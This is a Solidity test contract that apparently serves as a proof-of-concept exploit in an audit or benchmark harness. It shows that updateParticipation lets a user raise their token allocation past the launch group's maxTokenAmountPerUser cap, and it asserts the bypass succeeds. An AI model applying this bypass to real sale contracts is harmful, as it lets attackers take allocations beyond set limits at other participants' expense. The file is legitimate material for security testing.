// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_231_L08_r1 is ExhibitHarness {
    address attacker = address(0xA11CE);
    bytes32 constant USER_ID = bytes32(uint256(0x1234));
    bytes32 constant PART_ID = bytes32(uint256(0x5678));
    bytes32 constant NEW_PART_ID = bytes32(uint256(0x9abc));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupGroupWithLowerMax();
        _fundAttacker();
        _createInitialParticipation();
        _attemptOverCapUpdate();

        uint256 userTokens = launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID);
        assertGt(userTokens, 1500 * 10**18, "maxTokenAmountPerUser not bypassed");
    }

    function _setupGroupWithLowerMax() private {
        _setupLaunchGroup();
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);
        settings.maxTokenAmountPerUser = 1500 * 10**18;
        _updateLaunchGroupSettings(settings);
    }

    function _fundAttacker() private {
        vm.prank(user1);
        currency.transfer(attacker, 2000 * 10**18);
    }

    function _createInitialParticipation() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000 * 10**18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), 2000 * 10**18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attemptOverCapUpdate() private {
        UpdateParticipationRequest memory up = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART_ID,
            newLaunchParticipationId: NEW_PART_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 2000 * 10**18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory upSig = _signRequest(abi.encode(up));
        vm.prank(attacker);
        launch.updateParticipation(up, upSig);
    }
}
